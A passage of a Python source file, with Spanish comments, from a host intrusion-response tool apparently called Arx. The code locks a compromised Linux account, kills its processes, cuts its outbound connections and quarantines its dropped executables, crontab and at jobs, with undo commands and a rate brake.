    return out[:C2_MAX]


def _cut_c2(user: str, actor: dict, extra: list | None = None) -> list[str]:
    """Los destinos externos de la cuenta, cortados en salida (solo los suyos: lo compartido con otras cuentas, no)."""
    import ipaddress

    from arx.modules import netnew, response
    try:
        uid = pwd.getpwnam(user).pw_uid
    except KeyError:
        return []
    since = _since(actor)
    dests = list(netnew.destinations(uid, since)) + list(extra or [])
    for s in actor.get("signals") or []:   # lo que ya traía una señal (una reverse shell, una conexión de minero)
        t = (s.get("finding") or {}).get("target") or {}
        if t.get("ip") and isinstance(t.get("port"), int) and (s.get("finding") or {}).get("kind") != "auth_bruteforce":
            dests.append((str(t["ip"]), t["port"]))
    out, seen = [], set()
    for ip, port in dests:
        if (ip, port) in seen or port in C2_SKIP_PORTS or len(seen) >= C2_MAX:
            continue
        seen.add((ip, port))
        try:
            if not ipaddress.ip_address(ip).is_global:
                continue
        except ValueError:
            continue
        if netnew.shared(ip, port, uid, since):
            continue
        done = response.cut_c2(ip, port, user)
        if done:
            out.append(done)
    return out


def _looks_executable(path: str, st) -> bool:
    import stat as _stat
    if st.st_mode & (_stat.S_IXUSR | _stat.S_IXGRP | _stat.S_IXOTH):
        return True
    try:
        with open(path, "rb") as f:
            head = f.read(4)
    except OSError:
        return False
    return head == b"\x7fELF" or head[:2] == b"#!"


def _sweep_drops(user: str) -> list[str]:
    """Los ejecutables y scripts que la cuenta contenida dejó en /tmp, /var/tmp y /dev/shm, a la cuarentena (los que no
    llegaron a correr también: `/dev/shm/gogu` en el señuelo). Solo lo suyo, con un enlace y sin seguir enlaces."""
    import stat as _stat

    from arx.modules import response
    try:
        uid = pwd.getpwnam(user).pw_uid
    except KeyError:
        return []
    moved, seen = [], 0
    for base in _WRITABLE_PLACES:
        base = base.rstrip("/")
        for dirpath, dirnames, files in os.walk(base, followlinks=False):
            if dirpath.count("/") - base.count("/") >= SWEEP_DEPTH:
                dirnames[:] = []
            for name in files:
                seen += 1
                if seen > SWEEP_MAX:
                    break
                path = os.path.join(dirpath, name)
                try:
                    st = os.lstat(path)
                except OSError:
                    continue
                if not _stat.S_ISREG(st.st_mode) or st.st_uid != uid or st.st_nlink != 1 or st.st_size > SWEEP_FILE_MAX:
                    continue
                if not _looks_executable(path, st) or response.shared_exe(path) or not _actor_owns_dropper(path, user):
                    continue
                q = response.quarantine_file(path)
                if q:
                    moved.append(path)
    if not moved:
        return []
    return [tr("{n} file(s) it left in shared places moved to quarantine: {paths}", n=len(moved),
               paths=", ".join(moved[:6]) + (" …" if len(moved) > 6 else ""))]


_CRON_SPOOLS = ("/var/spool/cron/crontabs", "/var/spool/cron")
_AT_SPOOLS = ("/var/spool/cron/atjobs", "/var/spool/at")
LINGER_DIR = "/var/lib/systemd/linger"


def _drop_jobs(user: str) -> list[str]:
    """Su crontab y sus trabajos at, a la cuarentena; su linger (servicios de usuario que siguen sin sesión), fuera."""
    import stat as _stat

    from arx.modules import response
    try:
        uid = pwd.getpwnam(user).pw_uid
    except KeyError:
        return []
    out = []
    for spool in _CRON_SPOOLS:
        path = os.path.join(spool, user)
        try:
            st = os.lstat(path)
        except OSError:
            continue
        if _stat.S_ISREG(st.st_mode) and response.quarantine_file(path):
            out.append(tr("its crontab ({p}) moved to quarantine", p=path))
    for spool in _AT_SPOOLS:
        try:
            names = os.listdir(spool)
        except OSError:
            continue
        n = 0
        for name in names[:500]:
            path = os.path.join(spool, name)
            try:
                st = os.lstat(path)
            except OSError:
                continue
            if _stat.S_ISREG(st.st_mode) and st.st_uid == uid and not name.startswith(".") \
                    and response.quarantine_file(path):
                n += 1
        if n:
            out.append(tr("{n} at job(s) moved to quarantine", n=n))
    if os.path.exists(os.path.join(LINGER_DIR, user)):
        try:
            import subprocess
            if subprocess.run(["loginctl", "disable-linger", user], capture_output=True, timeout=15).returncode == 0:
                out.append(tr("its user services no longer run without a session (linger off)"))
        except (OSError, subprocess.SubprocessError):
            pass
    return out


def _can_log_in(user: str) -> bool:
    try:
        p = pwd.getpwnam(user)
    except KeyError:
        return False
    return p.pw_uid >= 1000 and not p.pw_shell.endswith(("nologin", "false"))


def contain(user: str, actor: dict, cfg: dict | None, enforce: bool) -> dict:
    """Todo lo que se hace ante una intrusión confirmada de `user`. Devuelve el informe."""
    from arx.modules import response
    priv = privilege(user)
    rep = {"user": user, "privilege": priv, "classes": sorted({s["cls"] for s in actor["signals"]}),
           "signals": [s["detail"] for s in actor["signals"]][:12], "ips": actor.get("ips") or [], "done": [],
           "enforce": enforce, "story": story_lines(user, actor, priv), "score": score(actor["signals"])[0],
           "fps": [sig.get("fp") for sig in actor["signals"] if sig.get("fp")]}
    if not enforce:
        rep["done"].append(tr("observe mode: with --enforce the account would have been locked, its processes ended "
                              "and its persistence removed"))
        rep["summary"] = _summary(rep)
        return rep
    rep["evidence"] = _evidence([s for s in actor["signals"] if s["cls"] in (EXEC, IMPACT)])
    if rep["evidence"]:
        rep["done"].append(tr("programs kept as evidence: {q}", q=", ".join(rep["evidence"])))
    # la cuenta: si puede entrar al sistema y no es la última de administración
    if _can_log_in(user) and priv != "root":
        ip = (actor.get("ips") or [""])[0]
        f = {"kind": "login_users", "sev": "crit", "detail": tr("intrusion confirmed on account {user}", user=user),
             "target": {"user": f"{user}@{ip}" if ip else user}, "fp_key": f"intrusion|{user}"}
        ident = response.contain_identity(f, tr("Arx, on its own: intrusion confirmed by deterministic signals"),
                                          cfg=cfg, indefinite_origin=True)
        rep["done"].append(ident.get("summary") or "")
        rep["locked"] = bool(ident.get("locked"))
        for other in (actor.get("ips") or [])[1:]:
            b = response._block_origin(other, user, cfg, indefinite=True)
            if b:
                rep["done"].append(b)
    # sus procesos implicados: los de una cuenta de servicio (bloquearla tumbaría el servicio), y los que aún vivan de
    # una cuenta ya bloqueada (lo lanzado como root desde su sesión no lo cierra el bloqueo de la cuenta)
    for s in actor["signals"]:
        if s["cls"] in (EXEC, IMPACT):
            done = _end(s.get("finding") or {}, user)
            if done:
                rep["done"].append(done)
    # su C2: los destinos a los que habló la cuenta en su ventana (señuelo, 9-dic: el cron del bot llamaba a su
    # servidor cada 30 min y nada lo cortaba). Lo que también usan otras cuentas (un espejo, un DNS) no se toca
    rep["done"] += _cut_c2(user, actor, _artifact_c2(user))
    # todo lo que dejó: sus ejecutables en los sitios compartidos (aunque no se hayan visto correr), y su crontab, sus
    # trabajos at y su linger aunque no haya un hallazgo propio de ellos
    rep["done"] += _sweep_drops(user) + _drop_jobs(user)
    # la persistencia: lo plantado a la cuarentena, lo cambiado de vuelta desde la bóveda
    for s in actor["signals"]:
        fi = s.get("finding") or {}
        if s["cls"] in (PERSIST, PRIVESC) and fi.get("kind") == "integrity" and (fi.get("target") or {}).get("path"):
            rep["done"].append(response._execute_tier2(fi))
        elif fi.get("kind") in ("suid_new", "sgid_new", "file_caps_new") and (fi.get("target") or {}).get("path"):
            rep["done"].append(response._execute_tier2(fi))
    # lo que esperaba la palabra de alguien por este actor ya está decidido
    fps = {s["fp"][:6] for s in actor["signals"]}
    pend = [p for p in response._load_pending() if p.get("id") not in fps]
    response._save_pending(pend)
    rep["summary"] = _summary(rep)
    response.record({"kind": "incident", "finding_kind": "intrusion", "sev": "crit", "tier": 2,
                     "detail": tr("intrusion confirmed on account {user}: {classes}", user=user,
                                  classes=classes_text(rep["classes"])),
                     "status": rep["summary"], "target": {"user": user, "ips": rep["ips"]},
                     "why": tr("an account that gets in, runs hidden or obfuscated programs, plants persistence or "
                               "reaches for privileges is not a user having a bad day"),
                     "new": True, "fp": f"intrusion:{user}", "graph": graph(user, actor),
                     "story": rep["story"]})
    return rep


_CLASS_LABEL = {ACCESS: "access", EXEC: "execution", PERSIST: "persistence", PRIVESC: "privilege escalation",
                EVASION: "evasion", IMPACT: "impact"}


def classes_text(classes) -> str:
    return ", ".join(tr(_CLASS_LABEL.get(c, c)) for c in classes)


def _summary(rep: dict) -> str:
    if not rep.get("enforce"):
        return tr("Intrusion confirmed on account {user} ({classes}). Observe mode: nothing was done.",
                  user=rep["user"], classes=classes_text(rep["classes"])) + "\n" + \
            "\n".join(f"  · {x}" for x in rep["done"] if x)
    lines = [tr("Arx contained an intrusion on account {user} on its own, without waiting: the signals were "
                "unambiguous ({classes}).", user=rep["user"], classes=classes_text(rep["classes"]))]
    lines += [f"  {x}" for x in (rep.get("story") or [])[1:9]]
    lines += [f"  · {x}" for x in rep["done"] if x]
    lines.append(tr("To undo: arx unlock {user} (the account) · arx restore (quarantined files) · arx undo (blocks).",
                    user=rep["user"]))
    return "\n".join(lines)


def step(findings: list[dict], cfg: dict | None, enforce: bool, now: datetime | None = None) -> list[dict]:
    """Desde el guardián, tras cada barrido: anota, confirma, contiene, y decide lo que lleva esperando de más."""
    with _lock:
        return _step(findings, cfg, enforce, now)


def note_now(findings: list[dict]) -> None:
    """Desde el vigía de exec (lo congelado en caliente no sale en el barrido): solo anota; decide el barrido."""
    with _lock:
        d = note(findings)
        config.write_json(_path(), d)


def _run_key(s: dict) -> tuple:
    t = (s.get("finding") or {}).get("target") or {}
    return s.get("fp"), tuple(sorted(str(p) for p in (t.get("pids") or [])))


def _step(findings: list[dict], cfg: dict | None, enforce: bool, now: datetime | None = None) -> list[dict]:
    from arx.modules import response
    now = now or _now()
    s = settings(cfg)
    d = load()
    pending = [{"kind": p.get("kind"), "sev": p.get("sev"), "detail": p.get("detail"), "target": p.get("target"),
                "fp_key": p.get("fp_key")} for p in response._load_pending()]
    note(list(findings) + pending, now, d)
    reports = []
    if s["mode"] == "autonomous":
        for user, actor in list(d["actors"].items()):
            if actor.get("contained_at"):
                try:
                    since = (now - datetime.fromisoformat(actor["contained_at"])).total_seconds()
                except ValueError:
                    since = WINDOW_S
                # que corra DE NUEVO: otro proceso, u otro programa, que no estaba en la historia ya contenida (lo que no
                # se pudo terminar no hace volver a contener cada 5 min)
                done = {_run_key(s) for s in actor.get("history") or []}
                runs_again = any(s.get("cls") in (EXEC, IMPACT) and _run_key(s) not in done
                                 for s in actor.get("signals") or [])
                if since < RECONTAIN_AFTER_S or not runs_again:
                    continue
            if score(actor["signals"])[0] >= STORY_OPEN:   # la historia, como un incidente que crece
                actor["privilege"] = privilege(user)
                if actor["privilege"] not in ("root", "unknown"):   # de root nunca hay contención: sus hallazgos ya avisan
                    _record_story(user, actor, actor["privilege"])
            if not confirmed(actor["signals"], "user"):
                continue    # la regla más permisiva primero: preguntar a sudoers solo si puede hacer falta
            priv = privilege(user)
            if not confirmed(actor["signals"], priv):
                continue
            if len(d["contained"]) >= MAX_PER_HOUR:
                response.record({"kind": "intrusion_brake", "sev": "high",
                                 "detail": tr("intrusion confirmed on {user}, but Arx already contained {n} in the last "
                                              "hour: waiting for you", user=user, n=MAX_PER_HOUR)})
                break
            rep = contain(user, actor, cfg, enforce)
            reports.append(rep)
            if enforce:
                actor["contained_at"] = now.isoformat()
                d["contained"].append(now.isoformat())
                # lo de esta historia pasa al historial: lo que vuelva a aparecer es una historia nueva
                actor["history"] = ((actor.get("history") or []) + actor["signals"])[-MAX_SIGNALS:]
                actor["signals"] = []
        if enforce:
            reports += decide_pending(s["decide_after_s"], now)
    config.write_json(_path(), d)
    if reports:
        try:
            from arx import notify
            from arx.modules import actions
            if notify.channels(cfg or {}):
                for r in reports:
                    buttons = actions.intrusion_offers(r["user"], r.get("summary") or "", r.get("fps")) \
                        if r.get("user") and r.get("enforce") and r.get("locked") else []
                    if r.get("user") and r.get("enforce"):   # su C2 y su origen, cortados sin plazo: tú decides
                        buttons += actions.block_decision_offers(f"intrusion:{r['user']}", r.get("summary") or "")
                    buttons = buttons or None
                    notify.send(r.get("summary") or str(r), cfg, actions=buttons)
        except Exception:  # noqa: BLE001 - el aviso nunca tumba la defensa
            pass
    return reports


# ── lo que espera de más: a los 60 s, si las señales son fuertes ─────────────
def _decidable(p: dict) -> bool:
    """¿Se ejecuta solo un pendiente al que nadie contestó? Solo con señales fuertes y nunca contra lo que pudo hacer
    quien administra: un cambio de configuración de una cuenta de administración (o sin autor) sigue esperando."""
    kind = p.get("kind")
    finding = {"kind": kind, "sev": p.get("sev"), "target": p.get("target") or {}, "detail": p.get("detail")}
    if _SEV.get(str(p.get("sev")), 0) < 3:
        return False
    user, _ips = actor_of(finding)
    priv = privilege(user) if user else "unknown"
    if kind in ("processes", "executables", "attack_tool", "cryptominer", "fileless_exec"):
        return priv in ("user", "service")     # lo de una cuenta normal o de servicio; lo de quien administra, no
    if kind == "integrity":
        group = str((p.get("target") or {}).get("file") or "")
        return group in _PERSIST_GROUPS and priv in ("user", "service")
    if kind in ("suid_new", "sgid_new", "file_caps_new"):
        return priv in ("user", "service")
    if kind == "uid0_account":
        return True
    return False


def _decide_process(p: dict) -> dict | None:
    """Un pendiente de proceso (lo retenido): sus procesos registrados, por su identidad, nunca «todos los de ese
    programa» (`_kill_and_quarantine`, que lo decide una persona, mata cualquier nginx o python del servidor y borra
    el binario: revisión de seguridad de P0). Y solo se quita el programa si es un dropper del actor."""
    from arx.modules import response
    with config.locked():
        pend = response._load_pending()
        if not any(x.get("id") == p["id"] for x in pend):
            return None
        response._save_pending([x for x in pend if x.get("id") != p["id"]])
    t = p.get("target") or {}
    user, _ips = actor_of({"kind": p.get("kind"), "target": t})
    return {**p, "executed": _end({"target": t}, user) or tr("no process left alive")}


def decide_pending(after_s: int, now: datetime | None = None) -> list[dict]:
    from arx.modules import response
    now = now or _now()
    out = []
    for p in list(response._load_pending()):
        try:
            at = datetime.fromisoformat(str(p.get("at")))
        except (TypeError, ValueError):
            continue
        if (now - at).total_seconds() < after_s or p.get("ai_action") or not _decidable(p):
            continue   # lo que propuso el operador IA sigue sus niveles: no se decide aquí
        if p.get("kind") in ("processes", "executables"):
            item = _decide_process(p)
        else:
            item = response.authorize_pending(p["id"])
        if not item:
            continue
        summary = tr("Arx decided on its own after {s} s without an answer: {what} → {done}", s=after_s,
                     what=str(p.get("detail") or "")[:160], done=str(item.get("executed") or "")[:240])
        response.record({"kind": "decided_alone", "sev": p.get("sev"), "detail": p.get("detail"), "result": summary})
        out.append({"summary": summary, "pending": p["id"]})
    return out
